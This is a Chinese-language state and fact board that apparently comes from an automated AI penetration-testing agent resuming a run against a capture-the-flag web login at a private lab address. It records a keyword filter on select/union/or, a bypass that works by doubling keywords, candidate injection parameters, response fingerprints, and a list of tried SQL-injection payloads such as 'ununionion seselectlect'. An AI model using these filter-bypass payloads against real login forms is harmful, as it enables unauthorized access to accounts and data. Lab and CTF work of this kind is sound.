# resume 时的状态与事实板（基于 run_20261118_092908）

- 恢复前: step=38, finished=True, 预算=40
- 恢复后: finished=False, 新预算 max_steps=60, 新存档=run_20261118_092908_resume_20261118_094511.json
- 跨运行历史: 32 条；已穷尽: 22 条；已试载荷: 16 条

## 提示词中的事实板
```
[目标] http://172.17.0.13:12254/
[过滤器 1] 来自 step 3：tokens = select/union/flag/or/ro/where；语义 str_ireplace：单趟扫描、非重叠、替换为空、大小写不敏感；替换为空的单趟替换 ⇒ 双写可复原（oorr→or、seselectlect→select）
[候选注入点] POST http://172.17.0.13:12254/ 参数 username,password,submit（step 3）
[候选注入点] POST http://172.17.0.13:12254/ 参数 username[],password,submit（step 37）
[目标响应基线] 21c664605dbb/200/1829 ×20（step 3,7,8,10,11,12,13,14）；540da77ed361/200/303 ×2（step 1,24）；c3edee0efaf6/404/276 ×1（step 23）；不同响应数 = 3
[停滞告警] 距离最近一次新的目标响应已经过去 13 步。继续改文件名、参数名、目录或扫描目标不会产生新证据；必须更换假设类别（例如从“找源码/找目录”切换到“构造能通过过滤的注入载荷”），或用 bypass_lab 求解 payload 后手工验证，或先做一次阳性对照证明入口会随输入变化。
[跨运行历史] 已加载 32 条此前运行的尝试（run_20261118_092908.json），这些组合不再具备新证据价值。
[已试载荷汇总] 以下输入已经试过，重复发送不会产生新响应，请换未出现过的假设：
  - url=http://172.17.0.13:12254/nonexistent_zzq_12345
  - url=http://172.17.0.13:12254/index.php
  - command=for p in config.php login.php db.php flag.php source.php admin.php che
  - command=curl -s -X POST http://172.17.0.13:12254/ -d 'username=admin&password=
  - body=username=1' ununionion seselectlect 1,'admin','21232f297a57a5a743894a0
  - body=username=1' ununionion seselectlect 1,'21232f297a57a5a743894a0e4a801fc
  - body=username[]=admin&password=admin&submit=登录
  - body=username=admin&password=admin'&submit=登录
[已穷尽] 22 个动作/参数组合已确认响应未变；再次原样发送会被守卫拒绝。
[已试载荷]（新=产生了此前未出现的目标响应；重复=目标响应未变；- = 该动作无响应指纹）
  - step 33 http_request body=------x Content-Disposition: form-data; name="username" 1' ununionion  → 21c664605dbb/200/1829（重复）
  - step 35 http_request body=username=admin'&password=admin&submit=登录 → 21c664605dbb/200/1829（重复）
  - step 36 http_request body=username=1' ununionion seselectlect 1,'21232f297a57a5a743894a0e4a801fc → 21c664605dbb/200/1829（重复）
  - step 37 http_request body=username[]=admin&password=admin&submit=登录 → 21c664605dbb/200/1829（重复）
  - step 38 http_request body=username=admin&password=admin'&submit=登录 → 21c664605dbb/200/1829（重复）
```